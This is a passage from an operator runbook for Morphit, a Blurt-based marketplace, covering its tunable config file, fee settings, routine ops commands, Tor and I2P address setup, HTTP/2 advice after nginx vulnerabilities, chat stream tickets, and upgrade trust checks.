You can run the checker yourself (it's a small Node
package) or just read its most recent report on the
Blurt Discord / in nalexadre's blog posts, which
publish periodic roundups.

### Updating your endpoint list

**Frontend:** nothing to update. Browsers reach only
this instance (`connect-src 'self'`); the indexer's list
below is what serves them.

**Relay:** update `MORPHIT_RELAY_BLURT_RPC` in the
relay's systemd/docker-compose env file and restart the
relay. Every entry must be `https://`.

**Indexer:** update per ADR-0010 deployment notes and
restart. The indexer is the most-sensitive component —
pick endpoints that are known to stay caught up with
the chain head.

### Common pitfalls

- **Don't list only one endpoint.** A single RPC is a
  single point of failure. Three endpoints is a
  reasonable minimum, five is robust.
- **Don't list only Cloudflare-fronted endpoints.** Part
  of Morphit's resilience promise is routing around
  single-vendor outages. Mix origins.
- **Don't list endpoints whose operators you distrust.**
  An RPC node can return falsified responses (e.g. lie
  about an account's balance) in ways the caller can't
  always detect. Witnesses are a reasonable trust
  heuristic — they have skin in the game via their
  witness position.
- **Don't hardcode endpoint lists in downstream forks
  without updating them.** The default list was accurate
  at ship time; a fork shipping stale defaults degrades
  the user experience of that fork's users.

## 23. The morphit.config.env file — operator-tunable knobs in one place

Morphit reads ~80 environment variables across the indexer
and relay. Most of them encode deployment specifics
(database URL, RPC endpoints, account names, log
destinations) that deployment automation manages — those
stay in your SystemD unit, Docker compose, or
`.env.production`. But a small set of variables are
operationally interesting *after* the service is up: the
BLURT/USD price fallback when the live feed is down, the
registration kill-switch you'd flip during a spam wave,
alert thresholds you'd tune as the instance grows.

For those, there's `morphit.config.env`: a single file
at the repo root with the small set of operator-tunable
variables, with prose comments explaining each.

### Where the file lives

`morphit.config.env` at the repo root. A template is
shipped as `ops/env/morphit.config.env.example` — copy it,
uncomment the lines you want to set, restart.

If your deployment runs from somewhere other than the repo
root, set `MORPHIT_OPERATOR_CONFIG_FILE` to the absolute
path of the file. The indexer and relay both honor this
env var.

### Precedence

The shipped units source the env files inside `ExecStart`
(`/opt/morphit/morphit.env`, then this file, then
`/etc/morphit/indexer.env` or `/etc/morphit/relay.env`; the last
assignment wins). A value in any of those files therefore wins over
a systemd `Environment=` line:

- `MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR=0.003` in
  `morphit.config.env` → wins over the same key in a systemd
  `Environment=` line, and loses to the same key in
  `/etc/morphit/indexer.env`.

So keep each operator-editable key in exactly one file —
`morphit.config.env` — and keep it out of `indexer.env`.

`morphit-ops edit` and `morphit-ops alt-address` see to this for what
they save in the installed `morphit.config.env` / `morphit.env` (v1.21.10;
not for another copy given with `--out`): a setting just saved that
`/etc/morphit/indexer.env` or `/etc/morphit/relay.env` also sets is
removed from there (a copy of the file is kept next to it,
`….bak-<number>`), the restart is offered (the relay too when its file
changed, or when its Blurt node list, the site's name, origin or
Tor/I2P/Lokinet address changed — its offline notes carry the name and
addresses), and after it the running services are checked for the new
values. A Blurt node list in one of those files that keeps the server
off public nodes (empty, or hidden `.onion`/`.i2p` nodes only) is kept,
and named: the list just saved is not used there. Each upgrade also
removes the
install-time copies of the site's name, tagline, contact link and
addresses that a server installed before v1.12.20 still has in
`indexer.env`, where `morphit.config.env` sets them too. After a
restart the indexer refreshes this site's own card on the Instances
page at once.

### What's in the file

The allowlist accepts **41 keys** — the complete set is
listed (commented, ready to uncomment) in
`ops/env/morphit.config.env.example` and enforced by
`@morphit/operator-config`. The handful you'd actually
reach for *after* launch are detailed below with their
purpose; the remainder (per-instance branding, SEO
overrides, alt-network addresses, the operator tag) are
the values `morphit-ops init` writes for you and are rarely
hand-edited. Anything NOT on the allowlist causes a clear
"you can't set that here" hard error at boot — so an
operator who pastes the wrong file (e.g., a deployment
`.env` with DATABASE_URL in it) gets a clean rejection
rather than silent corruption.

**Pricing — survives a Coingecko outage.**
`MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR` (default `0.001`,
renamed from the old `MORPHIT_INDEXER_BLURT_PRICE_USD` — if you
still have the old name set, switch it) is the absolute price
floor used when the live feed is unreachable. Live feeds always
win when reachable; this only kicks in during an outage. Update
it during prolonged outages so the indexer's emergency fallback
matches reality. See §13 for the full price-feed runbook.

**Registration kill-switch.** `MORPHIT_RELAY_SIGNUP_ENABLED`
(default `true`), set in `/etc/morphit/relay.env` (a value there
wins over `morphit.config.env` and over systemd `Environment=`).
Flip to `false` and restart the relay to stop new account
onboarding while existing users continue normally. For an instant
stop with no restart, `sudo touch /var/lib/morphit-relay/SIGNUPS_DISABLED`
(§18).
Use during active spam-account waves, maintenance, or
suspected drain attacks (§7, §18).

**Listing fee.** `MORPHIT_INDEXER_FEE_BASE_BLURT` (default
`125`) is the BLURT base fee per order listing.  It targets the
canonical ~12.5¢ USD-equivalent (`LISTING_FEE_USD.blurt` in
`@morphit/asset-registry`); at BLURT ≈ $0.002 that's about 60–62
BLURT.  **As of this base is chain-pinned and auto-tracked**
(see §40.3a): the canonical floor comes from the most recent
`morphit_release_v1` `treasury.blurt.base`, resolved chain-pin →
env exactly like the BTC/XMR amounts, so this env var is now your
**Plan-B fallback / local override** — used only on a fresh node
that hasn't seen a treasury-bearing release op yet, or if you
deliberately want a different local floor.  Rarely worth
changing on a single instance — listings posted on your
instance with non-standard fees look unusual to other
operators indexing the chain. Federation uniformity is
the value; deviation is a cost. **From 2026-11-01 00:00 UTC
(by block time) it is ignored** for new listings: every indexer
uses the base pinned at the listing's block, or 125 (§40.7, "The same fee rules on every node").

The fee model is BLURT-native (per the ADR-0011
amendment).  Earlier versions of this doc referenced
`MORPHIT_INDEXER_FEE_BASE_USD`, which was simplified out
of the codebase along with the USD-oracle dependency at
verification time.  Operators who want to track USD
parity should adjust `_FEE_BASE_BLURT` periodically as
BLURT's price drifts.

**Featured-slot bid floor.**
`MORPHIT_INDEXER_FEATURE_FEE_BLURT_PER_HOUR` (default `50`).
BLURT cost per hour of featured-slot time, for bids in blocks
before 2026-11-01 00:00 UTC. From then on every indexer prices a
bid at 50 BLURT/hour whatever this says, so a featured slot costs
the same on every instance (§40.7, "The same fee rules on every node").

**Verbose health.** `MORPHIT_INDEXER_VERBOSE_HEALTH`
(default `false`). Gates the fuller `/v1/health?verbose=1`
diagnostics — operator balances, explorer-pool circuit
state, drift/disagreement — that aren't useful to public
consumers and that NEW-9-8 keeps off by default. Toggle on
while debugging an operational issue; revert when done.
Note: per-source price-feed status in `morphit-ops health`
does NOT need this — it's operator-only and automatic (see
the verbose-mode note earlier in this section).

**Operator-balance alert thresholds.**
`MORPHIT_INDEXER_OPERATOR_BALANCE_RELAY_THRESHOLD_BLURT`
and `..._FEES_THRESHOLD_BLURT` (defaults `0` = disabled).
Set to non-zero values to receive LOW_BALANCE alerts when
your service accounts drop below the threshold. See §16
for the alert pipeline.

### What's NOT in the file (and why)

**Deployment specifics — DATABASE_URL, RPC_ENDPOINTS,
CHAIN_ID, OFFICIAL_POSTING_PUBKEY, FEE_RECIPIENT account
names.** A wrong value here corrupts state or takes the
service down. We want deployment automation (which gets
these right) to be the only path that sets them; a stray
paste of `morphit.config.env` mustn't be able to overwrite
them.

**Spam-economic constants — STRANGER_FEE_BASE_USD,
STRANGER_FEE_MAX_DOUBLINGS, STRANGER_FEE_WINDOW_MINUTES,
chat layer-3 caps.** These are deliberately uniform across
the federation. If a single operator could lower them,
their users get spammed and the whole federation's
reputation suffers. Changing them requires upstream code
changes and federation-wide consensus, not a local config
edit.

**Log destinations, listen ports, CORS allowlists.**
Operationally important but not "tunable in a hurry" —
they're set once at deployment and don't change in
response to live conditions. Keep them in your SystemD/
Docker config alongside the other deployment specifics.

### Example workflow — the live BLURT/USD feed is down, BLURT price moved

You notice the live feed (Coingecko) has been down for hours and another
exchange shows BLURT trading 30% higher than your last
known price.

1. SSH to the indexer box.
2. `cd /opt/morphit` (or wherever your repo lives).
3. If `morphit.config.env` doesn't exist yet:
   `cp ops/env/morphit.config.env.example morphit.config.env`.
4. Edit `morphit.config.env`:
   ```
   MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR=0.0026
   ```
5. `sudo systemctl restart morphit-indexer.service`.
6. The indexer logs will show:
   `[operator-config] loaded /opt/morphit/morphit.config.env (1 applied, 0 skipped — env wins)`.
7. When Coingecko comes back up, the live feed takes over
   automatically. The fallback only matters during the
   outage.

You don't need to revert step 4 when Coingecko returns —
the live feed wins whenever it's reachable. Leaving the
fallback at the more accurate value just means future
outages start from a better baseline.

### Example workflow — spam-signup wave

Health endpoint shows abnormal signup velocity. You want
to stop the bleeding while you investigate.

1. On the relay's server:
   `sudo touch /var/lib/morphit-relay/SIGNUPS_DISABLED`
   (no restart). Don't set `MORPHIT_RELAY_SIGNUP_ENABLED`
   in `morphit.config.env` for this: the relay reads
   `/etc/morphit/relay.env` after it, and the installer
   sets the same variable to `true` there, which wins.
2. New signups now return a clear "registration
   temporarily disabled" message within a second.
   Existing users keep working.
3. Investigate (§7, §18).
4. When safe: `sudo rm /var/lib/morphit-relay/SIGNUPS_DISABLED`.

### Example workflow — operator with strict deployment automation

You don't want to edit any config files on production
boxes; everything goes through Ansible/Terraform/whatever.
That's fine — the file is genuinely optional. Your
existing pipeline that sets `MORPHIT_*` env vars in the
SystemD unit continues to work exactly as before.
`morphit.config.env` is for operators who DO want a
human-edited file; if that's not you, ignore it.

### Verifying the file took effect

After restart, the indexer/relay logs include a line at
boot indicating what the loader did:

```
[operator-config] loaded /opt/morphit/morphit.config.env (2 applied, 1 skipped — env wins)
[operator-config] skipped (already in env): MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR
```

The `skipped` list is the key signal: if you edited a
value but it didn't take effect, it's because the OS env
already had it set. Either remove the env-var setting (in
SystemD/Docker) or accept that the env wins.

If the file is missing entirely:

```
[operator-config] no morphit.config.env found — using OS environment only
```

This is fine — it's the expected output for env-var-only
deployments.

### Adding new keys to the allowlist

Every key in the file is checked against an allowlist in
`packages/operator-config/src/index.ts`. Adding a new key
requires editing that allowlist (and the
`ops/env/morphit.config.env.example` template, and this section
of the runbook). The deliberate friction is the point —
each new operator-tunable lever is a new responsibility
to document and a new federation-uniformity question to
think about. Keep the surface small.



```sh
# Service control (systemd)
sudo systemctl status morphit-relay.service
sudo systemctl restart morphit-relay.service
sudo journalctl -u morphit-relay.service -f

# Relay log grep (structured logger — module prefix in brackets)
sudo journalctl -u morphit-relay.service | grep '\[relay-drainer\]'
sudo journalctl -u morphit-indexer.service | grep '\[witness-fee\]'

# JSON log mode (set MORPHIT_LOG_FORMAT=json in the service unit
# if you want to pipe logs into loki/vector/etc)
# sudo journalctl -u morphit-indexer.service | jq 'select(.module=="witness-fee")'

# On-chain checks
# open blocks.blurtwallet.com in browser; search for @morphit-relay

# Queue peek
psql "$MORPHIT_INDEXER_DATABASE_URL" -c "
    SELECT kind, recipient, amount_blurt, reason, error_count, broadcast_at
      FROM relay_pending_transfers
     ORDER BY created_at DESC
     LIMIT 20;"

# Check the relay's liquid BLURT balance (signups need fee + margin)
curl -s -H 'X-Morphit-Local-Health: 1' http://localhost:8080/v1/health | jq .blurt_balance

# Live price source status (indexer; needs MORPHIT_INDEXER_VERBOSE_HEALTH=true)
curl -s -H 'X-Morphit-Local-Health: 1' "http://localhost:8081/v1/health?verbose=1" | jq .diagnostics.price

# Finding I — check attestor eligibility for an account
curl -s "http://localhost:PORT/v1/attestor-eligibility/<account>" | jq

# Finding I — count accounts eligible to attest under 'steady' phase
# (for planning a future move to 'steady': that needs a release, §20)
psql "$MORPHIT_INDEXER_DATABASE_URL" -c \
  "SELECT COUNT(*) AS eligible_for_steady
     FROM accounts a
     LEFT JOIN account_loyalty al ON al.account = a.name
    WHERE a.created_block_time <= NOW() - INTERVAL '30 days'
      AND COALESCE(al.canonical_blurt_paid, 0) >= 100;"

# Finding H layer-2 — check if a chat pair is admitted
curl -s "http://localhost:PORT/v1/chat-admission/<me>/<peer>" | jq

# Finding H layer-2 — count stranger-fee payments collected
# (useful for tracking spam-prevention revenue + abuse patterns)
psql "$MORPHIT_INDEXER_DATABASE_URL" -c \
  "SELECT COUNT(*) AS fee_payments,
          SUM(amount_blurt)::text AS total_blurt,
          MIN(paid_at) AS first_payment,
          MAX(paid_at) AS most_recent
     FROM stranger_fees;"

# Fee-status filter regression guard (run in CI or pre-deploy)
cd /opt/morphit/apps/indexer && ../../node_modules/.bin/tsx scripts/fee-status-filter-lint.ts
```

### Alt-network addresses (Tor / Lokinet / I2P / Nostr / ENS) — the `alt-address` wizard

> **Tor onion is automatic.** Every instance gets a **basic v3 `.onion` by default** — privacy is the first priority. The setup wizard **generates one in the background** while you answer the other steps (a plain non-vanity address, instant — you never wait), writes `MORPHIT_INSTANCE_TOR_ADDRESS` so the **footer pill + the `Onion-Location` auto-redirect** light up automatically, and saves the Tor hidden-service key files to a `tor-hidden-service/` directory (`hs_ed25519_secret_key` 0600, `hs_ed25519_public_key`, `hostname`). The wizard **never asks** about Tor and **never overwrites** an address you set yourself — if `MORPHIT_INSTANCE_TOR_ADDRESS` is already in your environment or an existing config, that value is kept. To actually *serve* the onion, the `tor` Ansible role (`enable_tor`, default-on in `ops/ansible/group_vars/all.yml`) installs Tor and points its `HiddenServiceDir` at those generated keys; set `morphit_tor_key_src` to the `tor-hidden-service/` directory so Tor serves the **same** address the site advertises. A custom **vanity** `.onion` is still a manual step (generate with `scripts/generate-onion.sh` on your own hardware and paste it below) — neither the wizard nor this menu grinds vanity keys for you; pasting a vanity address simply replaces the basic one (and, being a manual value, is never overwritten).

> **I2P `.b32.i2p` is automatic too.** Every instance also gets a **basic `.b32.i2p` by default** — same privacy-first posture as the onion. The one difference: an I2P destination can't be minted in Node the way a Tor onion can (it bundles an encryption key — ElGamal/X25519 — plus an Ed25519 signing key), so the wizard uses your host's **i2pd** to mint the keyfile. That means **i2pd must be installed** for auto-generation (the `i2pd` Ansible role installs it; on a box that's already reached the I2P network this takes a few seconds). When i2pd is present the wizard mints a destination, derives its address as `base32(SHA-256(keyfile[0:391]))` — the standard I2P hash-of-destination, verified against i2pd itself — writes `MORPHIT_INSTANCE_I2P_B32_ADDRESS` so the **footer pill** lights up, and saves the i2pd keyfile plus a ready-to-append tunnel stanza to an `i2p-tunnel/` directory (`morphit-web.dat` 0600, `tunnel.conf`). The wizard **never overwrites** an address you already set (env var or existing config) or one you typed in the alt-network step — an **operable existing b32 is preserved**. If i2pd isn't installed, the wizard simply skips I2P (add it later from the menu). To actually *serve* it, the `i2pd` Ansible role (`enable_i2pd`, default-on in `ops/ansible/group_vars/all.yml`) installs i2pd, writes the `[morphit-web]` server tunnel (`signaturetype = 7`) to `tunnels.conf`, and installs your wizard keyfile — **only when the server has none**, so an operable keyfile on the box is never clobbered. Set `morphit_i2pd_key_src` to the `i2p-tunnel/` directory so i2pd serves the **same** address the site advertises; otherwise i2pd self-generates a *different* one (the role prints the `head -c 391 … | sha256sum | base32` command to read it, so you can update the env to match). A custom **vanity** `.b32.i2p` remains a manual step (`scripts/generate-i2p.sh`), replacing the basic one.

`morphit-ops alt-address` (also the **"Set up a Tor / Lokinet / I2P address"** main-menu item) is a guided **CRUD** tool for your privacy-network addresses. Pick an address type and it **shows the current value**, then offers **Replace · Delete · Back** (Delete removes the line from `morphit.config.env` and the pill from the footer). I2P now appears as **two separate menu choices** — the always-resolvable **b32** (`DOMAIN.b32.i2p`, generated) and an optional **vanity name** (`DOMAIN.i2p`, which you *register* with an i2p naming service and paste — not generated). For Tor / Lokinet / I2P-b32, "Replace" walks you through *generating* the address; the **I2P vanity name**, **Nostr**, and **ENS** (`DOMAIN.eth`) are values you already own/register elsewhere, so they just prompt for the value. An instance may set neither, one, or both i2p addresses. The relevant knobs:

| Variable | Footer field | Notes |
| --- | --- | --- |
| `MORPHIT_INSTANCE_TOR_ADDRESS` | `tor` | v3 `.onion` |
| `MORPHIT_INSTANCE_LOKINET_ADDRESS` | `lokinet` | full `.loki` **or** an ONS name |
| `MORPHIT_INSTANCE_I2P_B32_ADDRESS` | `i2p_b32` | always-resolvable `.b32.i2p` (preferred; the wizard WRITES this key) |
| `MORPHIT_INSTANCE_I2P_NAME_ADDRESS` | `i2p_name` | optional readable `name.i2p` (addressbook-dependent) |
| `MORPHIT_INSTANCE_I2P_ADDRESS` | — | legacy single var; still honored, routed to `i2p_b32`/`i2p_name` by suffix. The wizard reads it (as a fallback) and clears it whenever you set/delete the i2p address, so a value can't linger under two keys. |
| `MORPHIT_INSTANCE_NOSTR_PUBKEY` | `nostr` | Nostr public key — `npub1…` (bech32) or 64-char hex. The wizard rejects a private key (`nsec…`). Also editable via `morphit-ops edit → Branding & SEO`'s alt-networks section. The footer renders this as a "Nostr" pill linking to your instance's Nostr page; it also appears as an alt-network chip on your directory card. |
| `MORPHIT_INSTANCE_ENS_NAME` | `ens` | optional ENS `.eth` name (`DOMAIN.eth`) — a registered Ethereum name you point at this instance (typically via an ENS contenthash → IPFS copy of the site). Paste-only (nothing to generate); the wizard validates the `.eth` shape. Also editable via `morphit-ops edit → Branding & SEO`'s alt-networks section. The footer renders it as an "ENS" pill linking to the bare name (`https://<name>.eth`); not resolved server-side. ENS-aware browsers (Brave, MetaMask, etc.) resolve `<name>.eth` directly — Morphit deliberately does NOT route through a centralized ENS gateway (e.g. eth.limo), so the pill is a no-op in a vanilla browser without ENS support. |

The indexer reads these at startup and includes them in its instance announce; the frontend renders the footer pills from that announce at runtime. So a new/changed address appears after the indexer restarts — the `alt-address` / `edit` wizard **offers to do that for you** (press Enter at the prompt) — **no frontend rebuild needed.**

> **Your own directory card:** the bold name + alt-network chips on **your own** row of `/instances` come from a *cached* probe snapshot. The indexer never network-probes its own public URL (hairpin-NAT), so it now reads its own branding (`MORPHIT_INSTANCE_NAME`/`_TAGLINE`/`_CONTACT_URL` + these alt-network vars) straight from config and refreshes the cache on each self-probe. Your card therefore updates within one good-status probe cycle (~10 min) after the indexer restarts — not instantly like the footer (which reads the announce live). Previously the own-card name was stuck on your operator-account fallback regardless of `MORPHIT_INSTANCE_NAME`.

**Vanity reality differs per network** (the wizard is explicit about this):


- **Tor** — full prefix vanity via `mkp224o` (`scripts/generate-onion.sh <prefix>`). Time grows exponentially with prefix length.
- **I2P** — prefix vanity via `i2pd-tools`' `vain` (`scripts/generate-i2p.sh <prefix>`), but the `.b32.i2p` is `base32(sha256(destination))`, so only a *short* prefix is feasible (~1–5 chars quick, 6 ≈ minutes, 7+ hours). `vain` writes a `private.dat` that i2pd reads directly. A readable `name.i2p` is a registrar step (`reg.i2p`/`stats.i2p`), not local key-grinding.
- **Lokinet** — **no prefix vanity.** A `.loki` is the SNApp's ed25519 pubkey and Lokinet generates that keyfile itself (set `keyfile=` in `lokinet.ini` `[network]`, restart, read the address). There is no vanity-key import path and no `lokinet-vanity` tool. A readable `name.loki` is **ONS**: burn OXEN on-chain via the Oxen wallet (1–10 yr). `scripts/generate-lokinet.sh` prints the setup + ONS steps.

**Key-security model** (unchanged, matches `generate-onion.sh`'s long-standing design): vanity keys are generated on **operator hardware**, never committed (`hidden-services/` is git-ignored), and hand-carried to the box over SSH. Only the **public address** ever enters `morphit.config.env` → footer. For encrypting an alt-network service key at rest under the relay passphrase, see `import-altnet-key` / `export-altnet-key`. Since v1.18.0 `export-altnet-key --out=PATH` only creates a NEW file (mode 0600): if `PATH` already exists, or is a symlink, it writes nothing and says so. Delete a leftover file before exporting again, so no other user can pre-create the file and read the key.

**Putting a vanity Tor or I2P key in place.** A vanity key replaces the key files of the hidden service the installer already runs, so Tor or i2pd then serves the new address with no other change:

- **Tor:** the files `hs_ed25519_secret_key`, `hs_ed25519_public_key` and `hostname` in `/var/lib/tor/morphit`. They must belong to Tor's user (`debian-tor`), and the folder stays mode `700`, or Tor refuses them.
- **I2P:** the file `/var/lib/i2pd/morphit-web.dat`, owned by `i2pd`. The `[morphit-web]` tunnel in `/etc/i2pd/tunnels.conf` already uses that file.

Add no `HiddenServiceDir` lines to `torrc` and no second i2pd tunnel: the installer already set up and manages the hidden service and the tunnel. Copy the key to the server with `scp -O` (plain `scp` fails on a hardened server, which turns SFTP off). You do not need to type any of this from memory: on your server, `sudo morphit-ops alt-address` → Tor or I2P b32 → **Set it up** / **Replace it with a new one** prints the exact commands, each with the machine it runs on (your computer or the server), keeping a copy of the current key first. After you paste and save the new address, it checks whether this server's Tor (its `hostname` files) or i2pd (its `morphit-web` tunnel) really serves it, and says so.

---

## 24. HTTP/2 deployment requirement (Phase F.5 cross-page trade events)

**Bottom line:** keep HTTP/2 off on any nginx older than 1.30.7.
CVE-2026-123633 and CVE-2026-123007 let a stranger run code on the
server through nginx's HTTP/2 code, in every nginx before 1.30.7.
From v1.24.6 to v1.24.8 `morphit-ops upgrade` turned it off everywhere
(BunkerWeb `HTTP2=no`; `http2` taken off Morphit's nginx sites) and
checked the running nginx. Since v1.24.9 BunkerWeb runs 1.6.20 with
nginx 1.30.9 (§32, "BunkerWeb 1.6.20"), and HTTP/2 is on again there;
where BunkerWeb is still 1.5.10 (nginx 1.26.2) the upgrade keeps it off.
A tab works under HTTP/1.1 too (since v1.21.14), as every Tor and I2P
visitor always has; HTTP/2 leaves the most room.

### Why

Under HTTP/1.1, browsers limit concurrent connections to **6 per
origin**, and each open SSE stream holds one of those slots for its
lifetime. The cross-page trade-event listener (Phase F.5) used to hold
one chat stream open per recent peer — up to five — beside the inbox
stream (`/v1/chat-activity/:account/stream`) and the conversation on
screen (`/v1/chat/:a/:b/stream`): seven long-lived connections, so
sends and reads queued behind streams.

Since v1.21.14 (full chat audit, W-H2) the listener holds no stream of
its own. The inbox stream names the peer of every new message; on such
a ping the listener reads that conversation once (a chat stream opened
for its first answer and closed at once), one peer at a time — the app
caps the listener to **1** such read at a time. A tab therefore holds
at most three long-lived connections to its site: the inbox stream,
the open conversation, and this read. Under HTTP/2 the practical limit
is 100+ streams over a single TCP connection.

**Tor, I2P and Lokinet visitors are on HTTP/1.1 whatever you
configure.** A hidden-service origin is plain `http://` (a
registration refuses `https://` for one), and browsers speak HTTP/2
only over TLS. So for those visitors the 6-connections-per-host
limit always applies, and the HTTP/2 advice below helps only your
clearnet origin. What the server guarantees on its side is in
"Chat streams need a ticket" below: how many streams it lets one
client or one account hold, not how many a browser opens.

### How to verify

From a browser DevTools network tab on your deployment:

1. Load `/orderbook` or `/my/orders` while logged in
2. Inspect any SSE request (`/v1/chat/.../stream`)
3. **Protocol** column should show `h2` or `h3`, not `http/1.1`

From the command line:

```bash
curl -I --http2 https://your-instance.example/orderbook | head -1
# Should print: HTTP/2 200
```

### How to enable on nginx (only on nginx 1.30.7 or newer)

```nginx
server {
    listen 443 ssl http2;          # ← http2 keyword
    listen [::]:443 ssl http2;
    # ... rest of config
}
```

For HTTP/3 (optional, recommended if your nginx supports it):

```nginx
server {
    listen 443 quic reuseport;
    listen 443 ssl;
    http2 on;
    http3 on;
    add_header Alt-Svc 'h3=":443"; ma=86400';
    # ...
}
```

### How to enable on Caddy

Caddy enables HTTP/2 by default for HTTPS sites.  Nothing to
configure.  Verify with `curl -I --http2`.  (Caddy is not nginx;
the two nginx bugs above do not apply to it.)

### Symptoms of HTTP/1.1 deployment

- /my/orders badges stuck at "Payment pending" indefinitely
  even though the chat page shows the funds-sent message
- Browser DevTools shows multiple SSE requests in `pending`
  state for several minutes
- Network panel shows >6 simultaneous requests blocking each
  other

If the user complains "I never see paid trades update on
/my/orders," check how many tabs of the site they have open first
(while HTTP/2 is off, each tab holds up to three of the browser's six
connections to the site).

### The listener's stream count

The listener's own limit is `MAX_LISTENER_STREAMS` in
`apps/web/src/lib/trades/tradeEventListener.ts` (1, above).
Raising it costs every visitor connection slots (on Tor and I2P,
out of 6) as well as CPU and memory in the browser.

### Chat streams need a ticket (v1.21.14)

Both chat streams — `/v1/chat-activity/:account/stream` and
`/v1/chat/:a/:b/stream` — answer **403** with
`{"code":"stream_ticket_required","reason":…}` unless the URL
carries `?ticket=`. A ticket is
`<base64url JSON {"v":1,"a":account,"h":host,"e":expiry}>.<signature hex>`,
signed by the account's posting key over
`sha256("morphit-stream-ticket-v1\n" + <the base64url part>)`. The
browser signs it with the posting key. The indexer checks:

- `a` is the account the stream is for (the activity stream's
  account, or one of the two in a conversation);
- `h` is one of the names this instance answers to: the configured
  `MORPHIT_INDEXER_PUBLIC_ORIGIN`, `MORPHIT_INSTANCE_ORIGIN` and the
  configured Tor, I2P and Lokinet addresses — plus the `Host` the
  request arrived under, but only when it is a hidden address of a
  network you configured no address for — so a ticket made for one
  instance does not open streams on another;
- `e` is in the future and at most 372 days ahead. A browser signs its
  own ticket for 7 days and signs a new one daily, so a device clock
  up to six days slow still works; a paired desktop's ticket, signed by
  its phone, lasts the pairing's year (plus a week for a phone running
  fast). A ticket stops opening streams once the posting key changes;
- the signature recovers to the account's posting key, from the same
  lookup the fast path uses (this database, or two agreeing RPC
  operators when the key is not confirmed or the account has no row;
  such reads have their own ceiling of 30 a minute, separate from the
  ones message delivery uses, and a key on file that does not match
  is read again once). Tickets not seen before are checked at most
  100 a second for accounts whose key this instance holds and 40 a
  second for others; past that the stream answers 503 and the browser
  retries.

A ticket that checks out is remembered in memory for up to 10
minutes (never past its expiry), so a reconnect costs nothing and a
key rotated away stops opening streams soon after. `reason` is one of
`missing`, `malformed`, `expired`, `too_long`, `wrong_account`,
`wrong_host`, `bad_signature`, `key_unavailable`. A browser from
before v1.21.14 sends no ticket and gets 403 on both streams until
it reloads the new build. (403, not 401: BunkerWeb's bad-behavior ban
counts 401, and many visitors behind one address would otherwise get it
banned for an hour.)

**If chat messages show up about a minute late on your clearnet site**
(and at once over Tor), something between the frontend and the visitor is
buffering the live streams. BunkerWeb buffers what it relays unless the
response says `X-Accel-Buffering: no`, and nginx never passes that header
on by itself: the frontend's stream location must carry
`proxy_pass_header X-Accel-Buffering;` (shipped since v1.21.14;
`morphit-ops upgrade` rebuilds a frontend without it). Any other proxy you
put in front must not buffer `text/event-stream` either.

**If every chat stream answers 403 `wrong_host`**, the name your
visitors use is not one the indexer knows. Check
`MORPHIT_INSTANCE_ORIGIN` and the hidden-address settings, and that
your proxy forwards the `Host` header.

**Stream caps** (`apps/indexer/src/api/streamCaps.ts`, all answered
`503 stream_capacity` with `retry-after: 30`): 24 streams per client;
2,000 in total; 1,500 for every Tor/I2P visitor together (they reach
the indexer through your own proxy, so they share one client key).
Since v1.21.14 a ticketed chat stream that arrives through that
shared key counts against **its account** (12 per account) instead
of the per-client allowance, and streams WITHOUT a ticket through the
shared key are held to 1,000 of the 1,500 — so one anonymous client
can no longer hold every hidden-service user's live chat. Ticketed
streams still count toward the 1,500, so the other 500 of the 2,000
stay for clearnet. The
indexer reads the account from the ticket only after the signature
has checked out.


## 25. Going live — staging procedure + chain-switch

For pre-launch staging and the procedure to wipe-and-switch
to mainnet for real, see [`SWITCHING-NETWORKS.md`](SWITCHING-NETWORKS.md).

It walks through staging-on-mainnet (the recommended
pre-launch testing pattern) followed by a destructive
wipe-the-DB-and-switch-to-production procedure for the
launch transition.  Roughly 30 minutes for the staging
setup + 15 minutes for the launch switch.

Headline guidance:

- **Staging-on-mainnet is the recommended pre-launch
  pattern.**  Run a second Morphit instance with a separate
  Blurt account, separate Postgres database, separate config
  directory.  Same chain as production, isolated identity.
  This catches Postgres permissions, systemd setup, Caddy
  config, federation discovery, and the wizard end-to-end —
  everything a sysadmin shakedown actually needs.

- **The chain_id pin is a feature, not a bug.**  The indexer
  refuses to boot if its config's `MORPHIT_INDEXER_CHAIN_ID`
  differs from the value recorded in the `indexer_state`
  table.  This prevents accidental cross-chain corruption.
  To switch chains you MUST drop and recreate the database —
  there's no in-place switch.

- **Staging-and-production-on-mainnet is the same chain.**
  No chain-id change is needed when "switching" from staging
  to production in the recommended pattern; you just drop
  the staging DB, create a fresh production DB, and re-run
  the wizard with production credentials.  The wizard ships
  mainnet chain_id by default for both.

- **A community-maintained Blurt testnet exists** at
  `https://testnet-rpc.beblurt.com` but Morphit can't talk
  to it without code changes (mainnet asset symbol and
  address prefix are hardcoded in ~7 places).  Tracked in
  backlog §D as a deferred capability; not a pre-launch
  blocker.  See SWITCHING-NETWORKS.md appendix for context.

The full procedure including separate Postgres roles, separate
systemd units, archived configs for rollback safety, and
post-launch smoke testing is in `SWITCHING-NETWORKS.md`.

## 25b. Upgrading — what the upgrade trusts, and what the first upgrade still runs on old code

`docs/UPGRADING.md` walks through `morphit-ops upgrade` step by step. This section covers the v1.18.0 deep audit changes an operator can see.

**Which indexer the upgrade asks.** `upgrade` runs as root, and on a hidden-only node it takes the release version, its SHA-256 and the peers to download from from this node's own indexer. Until v1.18.0 it asked whatever answered first on `127.0.0.1`, `172.18.0.1` or `172.17.0.1`, port 8081, without checking who that was. Now:
- **Hidden-only is decided from the root-owned config:** an empty `MORPHIT_INDEXER_RPC_ENDPOINTS=` in the indexer's env files. A node whose chain reads are hidden-only counts as hidden-only even if another part of its "zero clearnet" badge is missing (for example no I2P address). Before, such a node fetched its upgrade from git.agorise.net over clearnet.
- **Only the configured address is asked** (`MORPHIT_INDEXER_LISTEN_HOST` / `MORPHIT_INDEXER_LISTEN_PORT`). The three addresses above are a fallback only when neither is set, and the first one with a listener is the only one asked.
- **The listener must be `morphit-indexer.service`.** As root, the upgrade traces the listening socket to its process and checks that process's cgroup. The release monitor runs unprivileged, so it checks that the socket belongs to the same user as the indexer's main process. If anything else holds the port, nothing is fetched, and the message names the process.
- **Override for installs that do not run the indexer under systemd:** `MORPHIT_UPGRADE_TRUST_LOCAL_INDEXER=1` on the command line (`sudo MORPHIT_UPGRADE_TRUST_LOCAL_INDEXER=1 morphit-ops upgrade`). It skips only the ownership check; every hash check still applies.

**What is refused now.**
- A release that is not newer than the one you run is not installed: the command says so and exits 0. `--allow-downgrade` installs an older release on purpose.
